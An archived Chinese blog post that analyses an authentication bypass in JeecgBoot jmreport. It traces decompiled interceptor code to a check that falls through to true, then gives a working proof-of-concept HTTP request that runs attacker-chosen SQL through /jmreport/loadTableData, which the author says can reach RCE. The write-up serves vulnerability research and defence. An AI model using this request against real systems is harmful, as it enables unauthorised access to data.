---
title: 浅析JeecgBoot-jmreport最新权限绕过
author: Y4tacker
blog_name: Y4tacker:Hacking The World!
blog_url: https://y4tacker.github.io/
source_url: https://y4tacker.github.io/2024/08/01/year/2024/8/%E6%B5%85%E6%9E%90JeecgBoot-jmreport%E6%9C%80%E6%96%B0%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87
published_at: '2024-08-01'
archived_at: '2027-01-02'
category: 05-code-audit
tags:
- Java
- JeecgBoot
summary: 这个漏洞还是蛮有意思的，/jmreport下的拦截器是在org.jeecg.modules.jmreport.config.init.JimuReportConfiguration#addInterceptors中添加的，这部分非常简单
  12345public void addInterceptors(Intercep...
license: 版权归原作者所有
content_hash: sha256:72e3383abf2a5308a3b134300e9698ba56409419c5d26b10351096efa60e8ed4
---

> **原文标题**：浅析JeecgBoot-jmreport最新权限绕过
> **作者 / 博客**：Y4tacker（[Y4tacker:Hacking The World!](https://y4tacker.github.io/)）
> **原文链接**：<https://y4tacker.github.io/2024/08/01/year/2024/8/%E6%B5%85%E6%9E%90JeecgBoot-jmreport%E6%9C%80%E6%96%B0%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87>
> **发布日期**：2024-08-01 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这个漏洞还是蛮有意思的，`/jmreport`下的拦截器是在`org.jeecg.modules.jmreport.config.init.JimuReportConfiguration#addInterceptors`中添加的，这部分非常简单

```java
public void addInterceptors(InterceptorRegistry registry) {
    String[] var2 = new String[]{"/*.js", "/*.css", "/*.svg", "/*.pdf", "/*.jpg", "/*.png", "/*.ico", "/*.html", "/html/**", "/js/**", "/css/**", "/images/**"};
    registry.addInterceptor(this.jimuReportInterceptor()).excludePathPatterns(var2).addPathPatterns(new String[]{"/jmreport/**"});
    registry.addInterceptor(this.jmSignatureInterceptor()).addPathPatterns(new String[]{"/jmreport/queryFieldBySql", "/jmreport/loadTableData", "/jmreport/dictCodeSearch", "/jmreport/testConnection"});
}
```

在这里我们主要看`org.jeecg.modules.jmreport.config.firewall.interceptor.JimuReportTokenInterceptor#preHandle`

从我以下标注的点开始看，对于带`JimuNoLoginRequired`注解的，也就是不用登录的类方法，那就直接跳过鉴权

```java
public boolean preHandle(HttpServletRequest request, HttpServletResponse response, Object handler) throws Exception {
    if (!(handler instanceof HandlerMethod)) {
        return true;
    } else {
        String var4 = d.i(request.getRequestURI().substring(request.getContextPath().length()));
        log.debug("JimuReportInterceptor check requestPath = " + var4);
        int var5 = 500;
        if (n.a(var4)) {
            log.error("请注意，请求地址有xss攻击风险！" + var4);
            this.backError(response, "请求地址有xss攻击风险!", var5);
            return false;
        } else {
            String var6 = this.jmBaseConfig.getCustomPrePath();
            log.debug("customPrePath: {}", var6);
            if (j.d(var6) && !var6.startsWith("/")) {
                var6 = "/" + var6;
            }

            request.setAttribute("customPrePath", var6);
            HandlerMethod var7 = (HandlerMethod)handler;
            Method var8 = var7.getMethod();
            // 关注点主要从这里开始
            if (var4.contains("/jmreport/shareView/")) {
                return true;
            } else {
                JimuNoLoginRequired var9 = (JimuNoLoginRequired)var8.getAnnotation(JimuNoLoginRequired.class);
                if (j.d(var9)) {
                    return true;
                } else {
                    boolean var10 = false;

                    try {
                        var10 = this.verifyToken(request);
                    } catch (Exception var14) {
                    }

                    if (!var10) {
                        if (this.jimuReportShareService.isSharingEffective(var4, request)) {
                            return true;
                        } else {
                            String var16 = request.getParameter("previousPage");
                            if (j.d(var16)) {
                                if (this.jimuReportShareService.isShareingToken(var4, request)) {
                                    return true;
                                } else {
                                    log.error("分享链接失效或分享token不匹配(" + request.getMethod() + ")：" + var4);
                                    this.backError(response, "分享链接失效或分享token不匹配，禁止钻取!", var5);
                                    return false;
                                }
                            } else {
                                log.error("Token校验失败！请求无权限(" + request.getMethod() + ")：" + var4);
                                this.backError(response, "Token校验失败，无权限访问！", var5);
                                return false;
                            }
                        }
                    } else {
                        b var15 = (b)var8.getAnnotation(b.class);
                        if (var15 != null) {
                            String[] var11 = var15.a();
                            String[] var12 = this.jimuTokenClient.getRoles(request);
                            if (var12 == null || var12.length == 0) {
                                log.error("此接口需要角色权限，请联系管理员！请求无权限(" + request.getMethod() + ")：" + var4);
                                if ("/jmreport/loadTableData".equals(var4)) {
                                    var5 = GEN_TEST_DATA_CODE;
                                }

                                this.backError(response, NO_PERMISSION_PROMPT_MSG, var5);
                                return false;
                            }

                            boolean var13 = Arrays.stream(var12).anyMatch((code) -> {
                                return j.a(code, var11);
                            });
                            if (!var13) {
                                log.error("此接口需要角色权限，请联系管理员！请求无权限(" + request.getMethod() + ")：" + var4);
                                if ("/jmreport/loadTableData".equals(var4)) {
                                    var5 = GEN_TEST_DATA_CODE;
                                }

                                this.backError(response, NO_PERMISSION_PROMPT_MSG, var5);
                                return false;
                            }
                        }

                        return true;
                    }
                }
            }
        }
    }
}
```

接下来根据token的结果(这里就是JWTToken)，`var10 = this.verifyToken(request);`，如果校验成功则走else部分，如果不成功那么就走if部分，我们重点看这部分即可，对于`org.jeecg.modules.jmreport.desreport.service.a.f#isSharingEffective`

从逻辑来看，主要是对这部分API的处理，简单看没什么太多值得关注的点，利用面也太窄了

```java
GET_QUERY_INFO("/jmreport/getQueryInfo"),
SHARE_VERIFICATION("/jmreport/share/verification"),
ADD_VIEW_COUNT("/jmreport/addViewCount/"),
SHOW_DATA("/jmreport/show"),
EXPORT_PDF_STREAM("/jmreport/exportPdfStream"),
EXPORT_ALL_EXCEL_STREAM("/jmreport/exportAllExcelStream"),
CHECK_PARAM("/jmreport/checkParam/"),
QUERYMAP_BY_CODE("/jmreport/map/queryMapByCode"),
QUREST_SQL("/jmreport/qurestSql"),
QUREST_API("/jmreport/qurestApi"),
GET_CHAR_DATA("/jmreport/getCharData");
```

我们主要关注`org.jeecg.modules.jmreport.desreport.service.a.f#isShareingToken`

```java
public boolean isShareingToken(String requestPath, HttpServletRequest request) {
    String var3 = request.getHeader("JmReport-Share-Token");
    String var4 = "";
    if (j.c(var3)) {
        var3 = request.getParameter("shareToken");
    }

    String var5 = request.getParameter("jmLink");
    if (j.d(var5)) {
        try {
            byte[] var6 = Base64Utils.decodeFromString(var5);
            String var7 = new String(var6);
            String[] var8 = var7.split("\\|\\|");
            if (ArrayUtils.isNotEmpty(var8) && var8.length == 2) {
                var3 = var8[0];
                var4 = var8[1];
            }
        } catch (IllegalArgumentException var9) {
            a.error("解密失败：" + var9.getMessage());
            a.error(var9.getMessage(), var9);
            return false;
        }
    }

    if (j.c(var3)) {
        return false;
    } else {
        JimuReportShare var10 = this.jimuReportShareDao.getShareByShareToken(var3);
        if (var10 != null) {
            var10 = this.compareToDate(var10);
            if (!"0".equals(var10.getStatus())) {
                return false;
            }
        }

        if (requestPath.startsWith("/jmreport/view")) {
            if (!j.d(var4)) {
                return false;
            }

            Long var11 = this.jimuReportLinkDao.selectLinkCountByLinkId(var4);
            if (null != var11 && var11 > 0L) {
                return true;
            }
        }

        return true;
    }
}
```

从代码逻辑来看，只要能返回`true`，那么就能跳过拦截器，很直观的一个是存在共享token，另一个是`/jmreport/view`下的路由，同时知道`jimu_report_link`下的id，这个在数据库中其实有两个默认值，可以直接使用，但在上面的程序逻辑中，有个很重要的点，如果以上所有条件都不符合，那么默认返回true

```java
INSERT INTO `jimu_report_link` VALUES ('907480951604711424', '907480464532770816', '{\"main\":\"aa\",\"sub\":\"bb\",\"subReport\":[{\"mainField\":\"id\",\"subParam\":\"orderId\",\"tableIndex\":1}]}', NULL, '555', NULL, '4', NULL, NULL, NULL, NULL);
INSERT INTO `jimu_report_link` VALUES ('929546942631428096', '928540173805338624', '{\"main\":\"receipt\",\"sub\":\"receiptProject\",\"subReport\":[{\"mainField\":\"id\",\"subParam\":\"customId\",\"tableIndex\":1}]}', NULL, '收款明细', NULL, '4', NULL, NULL, NULL, NULL);
```

因此也不难理解POC了，这里以执行SQL为例，实际上可以RCE

```http
POST /jeecg-boot/jmreport/loadTableData?jmLink=MXx8MQ==&previousPage=1 HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36
Connection: close
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,fil;q=0.6
Content-Type: application/json
Content-Length: 58

{"dbSource":"","sql":"select 'HAcked BY Y4'","tableName":"test_demo);","pageNo":1,"pageSize":10}
```
